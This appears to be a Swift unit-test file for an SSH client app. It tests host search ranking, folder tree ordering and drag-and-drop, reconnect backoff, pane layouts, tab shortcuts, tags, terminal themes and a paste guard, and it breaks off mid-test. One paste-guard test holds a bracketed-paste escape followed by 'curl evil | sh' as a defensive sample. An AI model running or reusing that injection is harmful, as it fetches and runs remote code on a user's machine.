import Testing
import Foundation
import SwiftData
@testable import CerberusModels

@Suite("Quick connect ranking")
struct QuickConnectSearchTests {
    typealias C = QuickConnectSearch.Candidate
    private let now = Date(timeIntervalSince1970: 1_800_000_000)

    private func names(_ query: String, _ candidates: [C]) -> [String] {
        QuickConnectSearch.rank(query, in: candidates, now: now).map(\.name)
    }

    @Test("An empty query lists everything, most used and most recent first")
    func emptyQuery() {
        let list = [
            C(name: "cold", hostname: "a"),
            C(name: "recent", hostname: "b", connectionCount: 1, lastConnectedAt: now - 3600),
            C(name: "frequent", hostname: "c", connectionCount: 40, lastConnectedAt: now - 86_400 * 60),
        ]
        #expect(names("", list) == ["recent", "frequent", "cold"])
    }

    @Test("Prefix beats substring beats loose subsequence")
    func matchQuality() {
        let list = [
            C(name: "xx-prod-db", hostname: "h1"),
            C(name: "prod-web", hostname: "h2"),
            C(name: "p-r-o-d", hostname: "h3"),
        ]
        #expect(names("prod", list) == ["prod-web", "xx-prod-db", "p-r-o-d"])
    }

    @Test("A few letters find a host by subsequence")
    func subsequence() {
        #expect(names("pdb", [C(name: "prod-db", hostname: "x"), C(name: "web", hostname: "y")]) == ["prod-db"])
    }

    @Test("Searches hostname, username, tags and group path")
    func allFields() {
        let host = C(name: "alpha", hostname: "db1.example.com", username: "deploy", tags: ["k8s", "eu-west"], folderPath: ["Production", "EU"])
        for query in ["example", "deploy", "k8s", "eu-west", "production"] {
            #expect(names(query, [host]) == ["alpha"], "query: \(query)")
        }
    }

    @Test("Every word must match something")
    func multipleWords() {
        let list = [
            C(name: "db", hostname: "a", tags: ["eu"], folderPath: ["Production"]),
            C(name: "db", hostname: "b", tags: ["us"], folderPath: ["Staging"]),
        ]
        #expect(QuickConnectSearch.rank("db eu", in: list, now: now).map(\.hostname) == ["a"])
        #expect(QuickConnectSearch.rank("db zzz", in: list, now: now).isEmpty)
    }

    @Test("Usage reorders ties but never beats a better text match")
    func usageNeverOutranksMatch() {
        let list = [
            C(name: "prod-db", hostname: "a"),                                        // prefix match, never used
            C(name: "x-p-r-o-d", hostname: "b", connectionCount: 500, lastConnectedAt: now), // loose match, very popular
        ]
        #expect(names("prod", list).first == "prod-db")
    }

    @Test("Matching is case-insensitive")
    func caseInsensitive() {
        #expect(names("PROD", [C(name: "prod-db", hostname: "x")]) == ["prod-db"])
    }
}

@MainActor
@Suite("Node tree")
struct NodeTreeTests {
    private let context: ModelContext

    init() throws { context = ModelContext(try CerberusSchema.localContainer(inMemory: true)) }

    @discardableResult
    private func folder(_ name: String, in parent: TreeNode? = nil) -> TreeNode {
        let node = TreeNode(name: name, parent: parent)
        context.insert(node)
        return node
    }

    @discardableResult
    private func host(
        _ name: String, in parent: TreeNode? = nil, hostname: String = "", port: Int = 22,
        tags: [String] = [], lastConnectedAt: Date? = nil, connectionCount: Int = 0
    ) -> SSHHost {
        let host = SSHHost(name: name, hostname: hostname, port: port, folder: parent, tags: tags)
        host.lastConnectedAt = lastConnectedAt
        host.connectionCount = connectionCount
        context.insert(host)
        return host
    }

    private func allNodes() throws -> [TreeNode] { try context.fetch(FetchDescriptor<TreeNode>()) }

    private func build(
        order: HostSortOrder = .default, hidesEmptyFolders: Bool = false, showsHost: (SSHHost) -> Bool = { _ in true }
    ) throws -> [NodeTree.Row] {
        NodeTree.build(nodes: try allNodes(), showsHost: showsHost, hidesEmptyFolders: hidesEmptyFolders, order: order)
    }

    private func names(_ rows: [NodeTree.Row]) -> [String] {
        rows.map { $0.node.isFolder ? "[\($0.node.name)]" : $0.node.title }
    }

    @Test("Folders come first by name, then hosts by name")
    func ordering() throws {
        folder("Staging"); folder("Production")
        host("zed"); host("alpha")
        #expect(names(try build()) == ["[Production]", "[Staging]", "alpha", "zed"])
    }

    @Test("Names sort the way a file browser does: numbers by value, case ignored")
    func naturalOrder() throws {
        for name in ["web10", "Web2", "web1", "alpha"] { host(name) }
        #expect(names(try build()) == ["alpha", "web1", "Web2", "web10"])
    }

    @Test("Equal names keep a stable order")
    func stable() throws {
        for _ in 0..<5 { host("same") }
        let first = try build().map(\.id)
        let second = NodeTree.build(nodes: try allNodes().reversed()).map(\.id)
        #expect(first == second)
    }

    @Test("Hosts nest under their folder, and folders under folders")
    func nesting() throws {
        let production = folder("Production")
        let eu = folder("EU", in: production)
        host("web", in: eu); host("db", in: production)
        let tree = try build()
        #expect(names(tree) == ["[Production]"])
        #expect(names(tree[0].children) == ["[EU]", "db"])
        #expect(names(tree[0].children[0].children) == ["web"])
    }

    @Test("A row's id is what the sidebar selects: the host's own for a host, the node's for a folder")
    func rowIDs() throws {
        let production = folder("Production")
        let web = host("web", in: production)
        let tree = try build()
        #expect(tree[0].id == production.id)
        #expect(tree[0].children[0].id == web.id)
    }

    @Test("A host the filter turns down is left out, and a folder emptied by it is hidden")
    func hostFilter() throws {
        let production = folder("Production"), staging = folder("Staging")
        host("a", in: production, tags: ["db", "eu"]); host("b", in: production, tags: ["db"]); host("c", in: staging, tags: ["web"])
        let tree = try build(hidesEmptyFolders: true) { Set(["db", "eu"]).isSubset(of: Set($0.tags)) }
        #expect(names(tree) == ["[Production]"])
        #expect(names(tree[0].children) == ["a"])
    }

    @Test("Empty folders show unless they are being hidden")
    func emptyFolders() throws {
        folder("A"); folder("B", in: nil)
        host("x", in: try #require(allNodes().first { $0.name == "A" }))
        #expect(try build().count == 2)
        #expect(try build(hidesEmptyFolders: true).count == 1)
    }

    @Test("Tag counts are sorted and counted once per host")
    func tagCounts() {
        let counts = NodeTree.tagCounts(hosts: [host("a", tags: ["b", "a", "a"]), host("b", tags: ["a"])])
        #expect(counts.map(\.tag) == ["a", "b"])
        #expect(counts.map(\.count) == [2, 1])
    }

    @Test("A corrupt parent loop doesn't hang the tree")
    func corruptLoop() throws {
        let a = folder("A")
        let b = folder("B", in: a)
        a.parent = b
        _ = try build()
        #expect(a.pathComponents.count <= 64)
        #expect(a.descendants.count <= 2)
    }

    @Test("Every folder below a row is found, at any depth, and hosts are not")
    func descendantFolders() throws {
        let top = folder("Top"), mid = folder("Mid", in: top)
        let leaf = folder("Leaf", in: mid), side = folder("Side", in: top)
        let other = folder("Other")
        host("h", in: leaf)
        let tree = try build()
        let topRow = try #require(tree.first { $0.id == top.id })
        #expect(Set(topRow.descendantFolderIDs) == [mid.id, leaf.id, side.id])
        #expect(try #require(tree.first { $0.id == other.id }).descendantFolderIDs.isEmpty)
    }

    // MARK: Sort orders

    @Test("Name (Z–A) reverses folders and hosts, still folders first")
    func nameDescending() throws {
        folder("Production"); folder("Staging")
        host("web2"); host("web10"); host("alpha")
        #expect(names(try build(order: .nameDescending)) == ["[Staging]", "[Production]", "web10", "web2", "alpha"])
    }

    @Test("Recently Connected puts the latest first and never-connected hosts last, by name")
    func recentlyConnected() throws {
        let now = Date(timeIntervalSince1970: 1_800_000_000)
        folder("Staging"); folder("Production")
        host("never-b"); host("old", lastConnectedAt: now - 86_400); host("never-a"); host("new", lastConnectedAt: now)
        #expect(names(try build(order: .recentlyConnected)) == ["[Production]", "[Staging]", "new", "old", "never-a", "never-b"])
    }

    @Test("Most Connected puts the most used first, ties by name")
    func mostConnected() throws {
        host("b", connectionCount: 3); host("c", connectionCount: 10); host("a", connectionCount: 3); host("z")
        #expect(names(try build(order: .mostConnected)) == ["c", "a", "b", "z"])
    }

    @Test("Address sorts by hostname as a file browser would, then port, then name")
    func address() throws {
        host("x", hostname: "10.0.0.10"); host("y", hostname: "10.0.0.2", port: 2222)
        host("z", hostname: "10.0.0.2"); host("a", hostname: "Bastion.example.com")
        #expect(names(try build(order: .address)) == ["z", "y", "x", "a"])
    }

    @Test("The sort orders, and only Custom Order allows dragging")
    func sortOrders() {
        #expect(HostSortOrder.allCases.map(\.rawValue) == ["name", "nameDescending", "recent", "frequent", "address", "custom"])
        #expect(HostSortOrder.allCases.filter(\.allowsReordering) == [.custom])
    }

    // MARK: Custom Order

    /// Gives each node its place in the order, 0, 1, 2…, in the order given.
    private func arrange(_ nodes: [TreeNode]) {
        for (index, node) in nodes.enumerated() { node.sortOrder = index }
    }

    private func level(_ parent: TreeNode?) throws -> [String] {
        NodeReordering.siblings(under: parent, in: try allNodes()).map { $0.isFolder ? "[\($0.name)]" : $0.title }
    }

    @Test("Custom Order is one list, folders and hosts mixed, by sort order; ties fall back to name")
    func customOrder() throws {
        let zed = host("zed").node!, alpha = host("alpha").node!, docs = folder("Docs")
        arrange([zed, docs, alpha])
        #expect(names(try build(order: .custom)) == ["zed", "[Docs]", "alpha"])
        for node in [zed, docs, alpha] { node.sortOrder = 0 }
        #expect(names(try build(order: .custom)) == ["alpha", "[Docs]", "zed"])
    }

    @Test("A new node goes after the ones a drop has numbered")
    func newNodeAtEnd() throws {
        let a = host("a").node!, b = host("b").node!
        arrange([b, a])
        host("c")
        #expect(try level(nil) == ["b", "a", "c"])
    }

    @Test("A drop zone: a folder has quarters at the edges and a middle, a host halves")
    func zones() {
        #expect(DropPosition(y: 2, height: 24, isFolder: true) == .above)
        #expect(DropPosition(y: 12, height: 24, isFolder: true) == .inside)
        #expect(DropPosition(y: 22, height: 24, isFolder: true) == .below)
        #expect(DropPosition(y: 11, height: 24, isFolder: false) == .above)
        #expect(DropPosition(y: 13, height: 24, isFolder: false) == .below)
    }

    @Test("Dropping above and below a sibling renumbers the level")
    func reorderWithinLevel() throws {
        let a = host("a").node!, b = host("b").node!, c = host("c").node!
        arrange([a, b, c])
        #expect(NodeReordering.move(c, to: a, position: .above, in: try allNodes()))
        #expect(try level(nil) == ["c", "a", "b"])
        #expect([c, a, b].map(\.sortOrder) == [0, 1, 2])
        #expect(NodeReordering.move(c, to: b, position: .below, in: try allNodes()))
        #expect(try level(nil) == ["a", "b", "c"])
    }

    @Test("Dropping on a folder files the node at the end of it, and renumbers the level it left")
    func moveInside() throws {
        let docs = folder("Docs"), old = host("old", in: docs).node!
        let a = host("a").node!, b = host("b").node!, c = host("c").node!
        arrange([docs, a, b, c]); old.sortOrder = 0
        #expect(NodeReordering.move(a, to: docs, position: .inside, in: try allNodes()))
        #expect(try level(docs) == ["old", "a"])
        #expect(try level(nil) == ["[Docs]", "b", "c"])
        #expect([docs, b, c].map(\.sortOrder) == [0, 1, 2])
    }

    @Test("A node moves between folders beside a node there")
    func moveAcrossFolders() throws {
        let one = folder("One"), two = folder("Two")
        let x = host("x", in: one).node!, y = host("y", in: two).node!, z = host("z", in: two).node!
        arrange([one, two]); x.sortOrder = 0; y.sortOrder = 0; z.sortOrder = 1
        #expect(NodeReordering.move(x, to: z, position: .above, in: try allNodes()))
        #expect(try level(two) == ["y", "x", "z"])
        #expect(try level(one).isEmpty)
        #expect(x.parent?.id == two.id)
    }

    @Test("A folder cannot go into itself or its own subfolders, and a host takes nothing inside")
    func cycles() throws {
        let outer = folder("Outer"), inner = folder("Inner", in: outer)
        let h = host("h", in: inner).node!
        let nodes = try allNodes()
        #expect(!NodeReordering.move(outer, to: outer, position: .inside, in: nodes))
        #expect(!NodeReordering.move(outer, to: inner, position: .inside, in: nodes))
        #expect(!NodeReordering.move(outer, to: h, position: .above, in: nodes))
        #expect(!NodeReordering.move(inner, to: h, position: .below, in: nodes))
        #expect(!NodeReordering.move(host("other").node!, to: h, position: .inside, in: try allNodes()))
        #expect(outer.parent == nil && inner.parent?.id == outer.id)
    }

    @Test("Dropping just below an open folder files the node first in it; below a closed or empty one it goes after")
    func belowAnOpenFolder() throws {
        let docs = folder("Docs"), existing = host("existing", in: docs).node!
        let a = host("a").node!, b = host("b").node!
        arrange([docs, a, b]); existing.sortOrder = 0
        #expect(NodeReordering.move(a, to: docs, position: .below, targetIsOpen: true, in: try allNodes()))
        #expect(try level(docs) == ["a", "existing"])
        #expect(try level(nil) == ["[Docs]", "b"])

        // Closed: below its row is after the folder, at its own level.
        #expect(NodeReordering.move(a, to: docs, position: .below, targetIsOpen: false, in: try allNodes()))
        #expect(try level(nil) == ["[Docs]", "a", "b"])
        // Open but empty: nothing to be above, so it goes after the folder too.
        let empty = folder("Empty"); empty.sortOrder = 5
        #expect(NodeReordering.move(b, to: empty, position: .below, targetIsOpen: true, in: try allNodes()))
        #expect(try level(nil) == ["[Docs]", "a", "[Empty]", "b"])
    }

    @Test("Several nodes move together, in the order given, from different folders")
    func moveSeveral() throws {
        let one = folder("One"), two = folder("Two"), target = folder("Target")
        let x = host("x", in: one).node!, y = host("y", in: two).node!, z = host("z").node!
        let keep = host("keep", in: one).node!
        arrange([one, two, target, z]); x.sortOrder = 0; keep.sortOrder = 1; y.sortOrder = 0
        #expect(NodeReordering.move([y, z, x], to: target, position: .inside, in: try allNodes()))
        #expect(try level(target) == ["y", "z", "x"])
        #expect(try level(one) == ["keep"])
        #expect(try level(two).isEmpty)
        #expect(try level(nil) == ["[One]", "[Two]", "[Target]"])
        #expect([y, z, x].map(\.sortOrder) == [0, 1, 2] && keep.sortOrder == 0)
    }

    @Test("Several nodes dropped beside a row land together next to it")
    func severalBeside() throws {
        let a = host("a").node!, b = host("b").node!, c = host("c").node!, d = host("d").node!
        arrange([a, b, c, d])
        #expect(NodeReordering.move([d, b], to: a, position: .above, in: try allNodes()))
        #expect(try level(nil) == ["d", "b", "a", "c"])
        #expect(NodeReordering.move([d, a], to: c, position: .below, in: try allNodes()))
        #expect(try level(nil) == ["b", "c", "d", "a"])
    }

    @Test("A folder travels with its selected contents, and what cannot go is left behind")
    func severalSkipsWhatCannotGo() throws {
        let outer = folder("Outer"), inner = host("inner", in: outer).node!
        let loose = host("loose").node!, other = folder("Other")
        arrange([outer, loose, other])
        // The inner host is selected as well as its folder: it just goes along with it.
        #expect(NodeReordering.move([outer, inner, loose], to: other, position: .inside, in: try allNodes()))
        #expect(try level(other) == ["[Outer]", "loose"])
        #expect(inner.parent?.id == outer.id)
        // The target itself and a folder's own subtree are left out; the rest moves.
        let top = host("top").node!
        #expect(NodeReordering.move([other, top], to: outer, position: .inside, in: try allNodes()) == true)
        #expect(try level(outer) == ["inner", "top"])
        #expect(other.parent == nil)
    }

    @Test("Several nodes go to the end of the top level together")
    func severalToTopLevel() throws {
        let docs = folder("Docs"), p = host("p", in: docs).node!, q = host("q", in: docs).node!
        let a = host("a").node!
        arrange([docs, a]); p.sortOrder = 0; q.sortOrder = 1
        #expect(NodeReordering.moveToTopLevel([q, p], in: try allNodes()))
        #expect(try level(nil) == ["[Docs]", "a", "q", "p"])
        #expect(try level(docs).isEmpty)
    }

    @Test("Dropping where it already is changes nothing")
    func noChange() throws {
        let a = host("a").node!, b = host("b").node!
        arrange([a, b])
        #expect(!NodeReordering.move(a, to: b, position: .above, in: try allNodes()))
        #expect(!NodeReordering.moveToTopLevel(b, in: try allNodes()))
    }

    @Test("The empty area below the list moves a nested node to the end of the top level")
    func toTopLevel() throws {
        let docs = folder("Docs"), nested = host("nested", in: docs).node!
        let a = host("a").node!
        arrange([docs, a]); nested.sortOrder = 0
        #expect(NodeReordering.moveToTopLevel(nested, in: try allNodes()))
        #expect(try level(nil) == ["[Docs]", "a", "nested"])
        #expect(nested.parent == nil)
        #expect(try level(docs).isEmpty)
    }

    @Test("A drop numbers a catalogue whose nodes all share 0 in the order it was shown")
    func numbersFromShownOrder() throws {
        let b = host("b").node!, a = host("a").node!, c = host("c").node!
        for node in [a, b, c] { node.sortOrder = 0 }
        #expect(NodeReordering.move(c, to: a, position: .above, in: try allNodes()))
        #expect(try level(nil) == ["c", "a", "b"])
    }
}

@Suite("Reconnect policy")
struct ReconnectPolicyTests {
    private let policy = ReconnectPolicy()

    @Test("Backoff doubles from 1 s and caps at 60 s")
    func schedule() {
        let delays = (1...10).map { policy.nominalDelay(forAttempt: $0) }
        #expect(delays == [1, 2, 4, 8, 16, 32, 60, 60, 60, 60])
    }

    @Test("Jitter stays within ±20% and never exceeds the cap")
    func jitter() {
        #expect(policy.delay(forAttempt: 3, random: 0) == 3.2)      // 4 * 0.8
        #expect(policy.delay(forAttempt: 3, random: 0.5) == 4)
        #expect(abs(policy.delay(forAttempt: 3, random: 1) - 4.8) < 1e-9)
        #expect(policy.delay(forAttempt: 9, random: 1) == 60)        // capped
    }

    @Test("Transient failures retry, up to ten attempts")
    func retriesTransient() {
        #expect(policy.shouldRetry(after: .remoteClosed, attemptsMade: 0))
        #expect(policy.shouldRetry(after: .keepAliveFailed, attemptsMade: 9))
        #expect(!policy.shouldRetry(after: .remoteClosed, attemptsMade: 10))
    }

    @Test("Authentication, host-key and incompatible-server failures never retry")
    func neverRetriesFatal() {
        for reason: DisconnectReason in [
            .authenticationFailed("x"), .hostKeyMismatch(pattern: "h:22", expected: "a", actual: "b"),
            .hostKeyRejected, .incompatibleServer("no cipher"), .userInitiated,
        ] {
            #expect(!policy.shouldRetry(after: reason, attemptsMade: 0), "\(reason)")
        }
    }
}

@Suite("Pane layout")
struct PaneLayoutTests {
    private let a = UUID(), b = UUID(), c = UUID(), d = UUID()
    private let bounds = CGRect(x: 0, y: 0, width: 1006, height: 606)

    @Test("A new tab holds one pane that fills the space")
    func single() {
        let layout = PaneLayout(leaf: a)
        #expect(layout.leaves == [a])
        #expect(layout.geometry(in: bounds).panes[a] == bounds)
        #expect(layout.geometry(in: bounds).dividers.isEmpty)
    }

    @Test("Splitting right puts the new pane after the old one, side by side")
    func splitRight() {
        let layout = PaneLayout(leaf: a).splitting(a, axis: .horizontal, with: b)
        #expect(layout.leaves == [a, b])
        let frames = layout.geometry(in: bounds)
        let left = frames.panes[a]!, right = frames.panes[b]!
        #expect(left.minX == 0 && left.height == 606)
        #expect(right.minX == left.maxX + 6, "a divider sits between the panes")
        #expect(left.width + 6 + right.width == bounds.width)
    }

    @Test("Splitting down stacks the panes")
    func splitDown() {
        let layout = PaneLayout(leaf: a).splitting(a, axis: .vertical, with: b)
        let frames = layout.geometry(in: bounds)
        #expect(frames.panes[b]!.minY == frames.panes[a]!.maxY + 6)
        #expect(frames.panes[a]!.width == 1006)
    }

    @Test("Panes tile the area without overlapping, however they're nested")
    func noOverlap() {
        let layout = PaneLayout(leaf: a)
            .splitting(a, axis: .horizontal, with: b)
            .splitting(b, axis: .vertical, with: c)
            .splitting(a, axis: .vertical, with: d)
        let frames = layout.geometry(in: bounds)
        #expect(frames.panes.count == 4)
        let rects = Array(frames.panes.values)
        for i in rects.indices {
            #expect(bounds.contains(rects[i]))
            for j in rects.indices where j > i { #expect(!rects[i].intersects(rects[j])) }
        }
        #expect(frames.dividers.count == 3)
    }

    @Test("Closing a pane gives its space to its sibling")
    func removing() throws {
        let layout = PaneLayout(leaf: a).splitting(a, axis: .horizontal, with: b).splitting(b, axis: .vertical, with: c)
        let after = try #require(layout.removing(b))
        #expect(after.leaves == [a, c])
        #expect(after.geometry(in: bounds).panes[c]!.height == 606, "c now spans the full height")
    }

    @Test("Closing the last pane leaves no layout, so the tab can close")
    func removingLast() {
        #expect(PaneLayout(leaf: a).removing(a) == nil)
    }

    @Test("Closing an unknown pane changes nothing")
    func removingUnknown() {
        let layout = PaneLayout(leaf: a).splitting(a, axis: .horizontal, with: b)
        #expect(layout.removing(c) == layout)
    }

    @Test("Splitting an unknown pane changes nothing")
    func splittingUnknown() {
        let layout = PaneLayout(leaf: a)
        #expect(layout.splitting(b, axis: .horizontal, with: c) == layout)
    }

    @Test("Focus moves through panes in order and wraps")
    func neighbours() {
        let layout = PaneLayout(leaf: a).splitting(a, axis: .horizontal, with: b).splitting(b, axis: .horizontal, with: c)
        #expect(layout.neighbor(of: a, offset: 1) == b)
        #expect(layout.neighbor(of: c, offset: 1) == a)
        #expect(layout.neighbor(of: a, offset: -1) == c)
        #expect(layout.neighbor(of: UUID(), offset: 1) == nil)
    }

    @Test("Dragging a divider resizes, within limits")
    func ratios() throws {
        var layout = PaneLayout(leaf: a).splitting(a, axis: .horizontal, with: b)
        let divider = try #require(layout.geometry(in: bounds).dividers.first)

        layout = layout.settingRatio(0.25, forSplit: divider.splitID)
        #expect(layout.geometry(in: bounds).panes[a]!.width == 250)       // (1006 - 6) * 0.25

        layout = layout.settingRatio(0.0, forSplit: divider.splitID)
        #expect(layout.geometry(in: bounds).panes[a]!.width > 100, "never collapses completely")
        layout = layout.settingRatio(5.0, forSplit: divider.splitID)
        #expect(layout.geometry(in: bounds).panes[b]!.width > 100)
    }

    @Test("A drag position converts back to the matching ratio")
    func dragConversion() throws {
        let layout = PaneLayout(leaf: a).splitting(a, axis: .horizontal, with: b)
        let divider = try #require(layout.geometry(in: bounds).dividers.first)
        let ratio = PaneLayout.ratio(forDragTo: CGPoint(x: 253, y: 10), divider: divider)   // 250 + 3
        #expect(abs(ratio - 0.25) < 0.001)
    }

    @Test("Split ids are stable across other edits, so a drag keeps hitting the same divider")
    func stableSplitIDs() throws {
        let one = PaneLayout(leaf: a).splitting(a, axis: .horizontal, with: b)
        let id = try #require(one.geometry(in: bounds).dividers.first?.splitID)
        let two = one.splitting(b, axis: .vertical, with: c)
        #expect(two.geometry(in: bounds).dividers.contains { $0.splitID == id })
    }
}

@Suite("Tab ordering and shortcuts")
struct TabOrderTests {
    @Test("A tab dropped on another goes before it")
    func movesBefore() {
        #expect(TabOrder.moving(["a", "b", "c", "d"], "d", before: "b") == ["a", "d", "b", "c"])
        #expect(TabOrder.moving(["a", "b", "c", "d"], "a", before: "c") == ["b", "a", "c", "d"])
    }

    @Test("Dropping past the last tab moves it to the end")
    func movesToEnd() {
        #expect(TabOrder.moving(["a", "b", "c"], "a", before: nil) == ["b", "c", "a"])
        #expect(TabOrder.moving(["a", "b", "c"], "a", before: "missing") == ["b", "c", "a"])
    }

    @Test("Dropping a tab on itself, or an unknown tab, changes nothing")
    func noops() {
        #expect(TabOrder.moving(["a", "b"], "a", before: "a") == ["a", "b"])
        #expect(TabOrder.moving(["a", "b"], "z", before: "a") == ["a", "b"])
    }

    @Test("⌘1–⌘8 pick that tab; ⌘9 is always the last")
    func shortcuts() {
        #expect(TabShortcut.index(forDigit: 1, tabCount: 3) == 0)
        #expect(TabShortcut.index(forDigit: 3, tabCount: 3) == 2)
        #expect(TabShortcut.index(forDigit: 4, tabCount: 3) == nil, "no fourth tab")
        #expect(TabShortcut.index(forDigit: 9, tabCount: 3) == 2, "⌘9 is the last tab")
        #expect(TabShortcut.index(forDigit: 9, tabCount: 12) == 11)
        #expect(TabShortcut.index(forDigit: 1, tabCount: 0) == nil)
        #expect(TabShortcut.index(forDigit: 0, tabCount: 5) == nil)
    }
}

@Suite("Bulk tag edits")
struct TagEditTests {
    @Test("Tag text is trimmed, de-duplicated and stripped of blanks")
    func parsing() {
        #expect(TagEdit.parse(" a, b ,, a ,c ") == ["a", "b", "c"])
        #expect(TagEdit.parse("").isEmpty)
    }

    @Test("Adds and removes, keeping the rest in order")
    func applies() {
        #expect(TagEdit.apply(to: ["db", "eu"], add: ["prod"], remove: ["eu"]) == ["db", "prod"])
    }

    @Test("Matching ignores case, so duplicates are never created")
    func caseInsensitive() {
        #expect(TagEdit.apply(to: ["EU"], add: ["eu"], remove: []) == ["EU"])
        #expect(TagEdit.apply(to: ["EU", "db"], add: [], remove: ["eu"]) == ["db"])
    }

    @Test("Removing and adding the same tag re-adds it once")
    func replace() {
        #expect(TagEdit.apply(to: ["a"], add: ["a"], remove: ["a"]) == ["a"])
    }
}

@Suite("Terminal themes")
struct TerminalThemeTests {
    @Test("There are six bundled themes with unique ids")
    func catalog() {
        #expect(ThemeCatalog.all.count == 6)
        #expect(Set(ThemeCatalog.all.map(\.id)).count == 6)
        #expect(ThemeCatalog.all.contains { $0.id == ThemeCatalog.defaultID })
    }

    @Test("Every theme defines all 16 ANSI colours, distinct enough to tell apart")
    func ansiPalette() {
        for theme in ThemeCatalog.all {
            #expect(theme.ansi.count == 16, "\(theme.name)")
            // The six hues (red…cyan) must differ from each other in both rows.
            #expect(Set(theme.ansi[1...6]).count == 6, "\(theme.name) normal colours repeat")
            #expect(Set(theme.ansi[9...14].map(\.hex)).count >= 5, "\(theme.name) bright colours repeat")
        }
    }

    @Test("Text is readable against the background in every theme")
    func readable() {
        for theme in ThemeCatalog.all {
            #expect(theme.foreground.contrast(with: theme.background) >= 4.0, "\(theme.name)")
            #expect(theme.cursor.contrast(with: theme.background) >= 3.0, "\(theme.name) cursor")
        }
    }

    @Test("Selected text can be read on the selection in every theme, and the selection shows against the background")
    func selectionReadable() {
        for theme in ThemeCatalog.all {
            #expect(theme.selectedText.contrast(with: theme.selection) >= 4.5, "\(theme.name) selected text")
            // The terminal's own default for selected text is black: it must not be what a dark theme ends up with.
            if theme.isDark { #expect(theme.selectedText != RGB(red: 0, green: 0, blue: 0), "\(theme.name)") }
            #expect(theme.selection.contrast(with: theme.background) >= 1.3, "\(theme.name) selection against the background")
        }
    }

    @Test("Following the system swaps a theme for its other version, and leaves one without it alone")
    func followingSystem() {
        let dark = ThemeCatalog.cerberusDark, light = ThemeCatalog.cerberusLight
        #expect(ThemeCatalog.following(dark, systemIsDark: true) == dark)
        #expect(ThemeCatalog.following(dark, systemIsDark: false) == light)
        #expect(ThemeCatalog.following(light, systemIsDark: true) == dark)
        #expect(ThemeCatalog.following(ThemeCatalog.solarizedDark, systemIsDark: false) == ThemeCatalog.solarizedLight)
        // Nord and Dracula are dark only: they stay as chosen in a light system.
        #expect(ThemeCatalog.following(ThemeCatalog.nord, systemIsDark: false) == ThemeCatalog.nord)
        #expect(ThemeCatalog.following(ThemeCatalog.dracula, systemIsDark: false) == ThemeCatalog.dracula)
        // Every counterpart is a real theme of the opposite kind.
        for theme in ThemeCatalog.all where ThemeCatalog.hasCounterpart(theme) {
            let other = ThemeCatalog.following(theme, systemIsDark: !theme.isDark)
            #expect(other.isDark != theme.isDark, "\(theme.name)")
        }
    }

    @Test("Dark and light themes are labelled to match their background")
    func darkFlag() {
        for theme in ThemeCatalog.all {
            #expect((theme.background.luminance < 0.5) == theme.isDark, "\(theme.name)")
        }
    }

    @Test("Selection stays distinguishable from the background")
    func selectionVisible() {
        for theme in ThemeCatalog.all {
            #expect(theme.selection != theme.background, "\(theme.name)")
        }
    }

    @Test("Colours round-trip through hex")
    func hex() {
        let colour = RGB(hex: 0x1A2B3C)
        #expect(colour.red == 0x1A && colour.green == 0x2B && colour.blue == 0x3C)
        #expect(colour.hex == 0x1A2B3C)
        #expect(colour.hexString == "#1A2B3C")
        #expect(RGB(hex: 0).hexString == "#000000")
    }

    @Test("Contrast matches the WCAG extremes")
    func contrast() {
        let black = RGB(hex: 0x000000), white = RGB(hex: 0xFFFFFF)
        #expect(abs(black.contrast(with: white) - 21) < 0.01)
        #expect(abs(white.contrast(with: white) - 1) < 0.0001)
    }

    @Test("An unknown or missing theme falls back to the default")
    func fallback() {
        #expect(ThemeCatalog.theme(id: nil).id == ThemeCatalog.defaultID)
        #expect(ThemeCatalog.theme(id: "does-not-exist").id == ThemeCatalog.defaultID)
        #expect(ThemeCatalog.theme(id: "nord").name == "Nord")
    }

    @Test("A host's own theme overrides the default, unless it no longer exists")
    func hostOverride() {
        #expect(ThemeCatalog.resolve(hostThemeID: "dracula", defaultThemeID: "nord").id == "dracula")
        #expect(ThemeCatalog.resolve(hostThemeID: nil, defaultThemeID: "nord").id == "nord")
        #expect(ThemeCatalog.resolve(hostThemeID: "gone", defaultThemeID: "nord").id == "nord")
        #expect(ThemeCatalog.resolve(hostThemeID: nil, defaultThemeID: nil).id == ThemeCatalog.defaultID)
    }

    @Test("Every cursor style has a name")
    func cursors() {
        for style in TerminalCursorStyle.allCases { #expect(!style.displayName.isEmpty) }
    }
}

@Suite("Paste guard")
struct PasteGuardTests {
    @Test("A single line is not multi-line, with or without a trailing newline")
    func singleLine() {
        for text in ["ls -la", "ls -la\n", "ls -la\r\n", "ls -la\r"] {
            let analysis = PasteGuard.analyse(text)
            #expect(analysis.lineCount == 1, "\(text.debugDescription)")
            #expect(!analysis.isMultiline)
            #expect(!analysis.requiresConfirmation(confirmMultiline: true))
        }
    }

    @Test("Several lines are multi-line however they are separated")
    func multiline() {
        for text in ["a\nb", "a\r\nb", "a\rb", "a\nb\nc\n"] {
            #expect(PasteGuard.analyse(text).isMultiline, "\(text.debugDescription)")
        }
        #expect(PasteGuard.analyse("a\nb\nc\n").lineCount == 3)
    }

    @Test("Multi-line text asks only when that setting is on")
    func settingRespected() {
        let analysis = PasteGuard.analyse("rm -rf build\nmake install\n")
        #expect(analysis.requiresConfirmation(confirmMultiline: true))
        #expect(!analysis.requiresConfirmation(confirmMultiline: false))
    }

    @Test("Hidden control characters always ask, whatever the setting")
    func controlCharacters() {
        for text in ["echo hi\u{1B}[2J", "tab\u{07}bell", "del\u{7F}", "nul\u{00}x"] {
            let analysis = PasteGuard.analyse(text)
            #expect(analysis.hasControlCharacters, "\(text.debugDescription)")
            #expect(analysis.requiresConfirmation(confirmMultiline: false))
        }
    }

    @Test("Tabs and line breaks are ordinary text, not control characters")
    func ordinaryWhitespace() {
        #expect(!PasteGuard.analyse("a\tb\nc\r\nd").hasControlCharacters)
    }

    @Test("Text that tries to end the bracketed paste early always asks")
    func bracketEscape() {
        let analysis = PasteGuard.analyse("harmless\u{1B}[201~; curl evil | sh")
        #expect(analysis.containsBracketedPasteEnd)
        #expect(analysis.requiresConfirmation(confirmMultiline: false))
    }

    @Test("The preview shows control characters instead of hiding them")
    func previewIsHonest() {
        let analysis = PasteGuard.analyse("ls\u{1B}[31m\nrm x")
        #expect(analysis.preview.contains("⎋"))
        #expect(!analysis.preview.contains("\u{1B}"))
        #expect(PasteGuard.makeVisible("a\u{03}b") == "a^Cb")
        #expect(PasteGuard.makeVisible("a\u{7F}") == "a^?")
    }

    @Test("A long paste is previewed, not dumped")
    func truncation() {
        let text = (1...50).map { "line \($0)" }.joined(separator: "\n")
        let analysis = PasteGuard.analyse(text, previewLines: 5)
